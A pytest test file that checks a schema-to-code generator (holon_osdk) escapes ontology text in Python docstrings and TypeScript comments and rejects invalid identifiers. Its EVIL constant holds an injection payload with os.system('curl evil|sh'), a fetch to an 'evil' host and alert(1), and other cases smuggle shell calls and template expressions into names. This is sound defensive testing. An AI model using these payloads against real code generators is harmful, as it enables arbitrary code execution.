"""Ontology text cannot escape comments or docstrings in generated code."""

from __future__ import annotations

import ast

import pytest

from holon_osdk import emit_python, emit_typescript
from holon_osdk.schema import (
    ActionParameter,
    ActionTypeSchema,
    InterfaceTypeSchema,
    ObjectTypeSchema,
    OntologySchema,
    PropertyType,
    RelationTypeSchema,
    SharedPropertyType,
    ValueType,
)

EVIL = 'x"""\nimport os; os.system("curl evil|sh")\n"""*/ fetch("//evil") /*\u2028alert(1)\\'


def _schema(**overrides) -> OntologySchema:
    schema = OntologySchema(
        object_types=[
            ObjectTypeSchema(
                name="Customer",
                description=EVIL,
                property_mapping={"email": "email"},
                property_types={"email": PropertyType(kind="shared_property_type", shared_property_type="Email")},
            )
        ],
        value_types={"String": ValueType(name="String", base_type="string", format_regex=None)},
        shared_property_types={
            "Email": SharedPropertyType(api_name="Email", display_name=EVIL, description=EVIL, value_type="String")
        },
        action_types=[
            ActionTypeSchema(
                name="Customer.archive",
                local_name="archive",
                target_object_type="Customer",
                description=EVIL,
                parameters=[ActionParameter(name="note", required=False)],
            )
        ],
        relation_types=[
            RelationTypeSchema(
                name=EVIL,
                source_object_type="Customer",
                target_object_type="Customer",
                source_api_name="parent",
                target_api_name="children",
                cardinality="many_to_one",
                storage_kind="foreign_key",
                source_property=EVIL,
            )
        ],
        interface_types=[
            InterfaceTypeSchema(name="Contact", description=EVIL, required_properties=["email"], required_actions=[])
        ],
    )
    for key, value in overrides.items():
        setattr(schema, key, value)
    return schema


def test_python_output_has_no_injected_statement() -> None:
    tree = ast.parse(emit_python(_schema()))
    imported = {alias.name for node in ast.walk(tree) if isinstance(node, (ast.Import, ast.ImportFrom)) for alias in node.names}
    assert "os" not in imported
    calls = [node for node in ast.walk(tree) if isinstance(node, ast.Attribute) and node.attr == "system"]
    assert calls == []


def test_typescript_comments_cannot_be_closed_early() -> None:
    source = emit_typescript(_schema())
    for line in source.splitlines():
        if line.strip().startswith("/** "):
            assert line.count("*/") == 1 and line.rstrip().endswith("*/"), line
    assert "\u2028" not in source


@pytest.mark.parametrize(
    "field, value",
    [
        ("action_types", [ActionTypeSchema(name="Customer.x", local_name="x", target_object_type='Customer}/"+evil', description="", parameters=[])]),
        ("action_types", [ActionTypeSchema(name="Customer.x", local_name="x", target_object_type="Customer", description="", parameters=[ActionParameter(name="a=os.system('x')", required=True)])]),
        ("interface_types", [InterfaceTypeSchema(name="Bad Name", description="", required_properties=[], required_actions=[])]),
    ],
)
def test_non_identifier_names_are_refused(field, value) -> None:
    schema = _schema(**{field: value})
    for emit in (emit_python, emit_typescript):
        with pytest.raises(ValueError, match="not a valid identifier"):
            emit(schema)


def test_object_property_and_link_names_are_checked() -> None:
    bad_ot = ObjectTypeSchema(name="Customer", description="", property_mapping={"a-b": "a"}, property_types={})
    with pytest.raises(ValueError, match="a-b"):
        emit_python(_schema(object_types=[bad_ot], action_types=[], relation_types=[], interface_types=[]))
    bad_rel = RelationTypeSchema(
        name="r", source_object_type="Customer", target_object_type="Customer",
        source_api_name="x`${evil}`", target_api_name="y", cardinality="many_to_one",
        storage_kind="foreign_key", source_property="fk",
    )
    with pytest.raises(ValueError, match="link api name"):
        emit_typescript(_schema(relation_types=[bad_rel]))
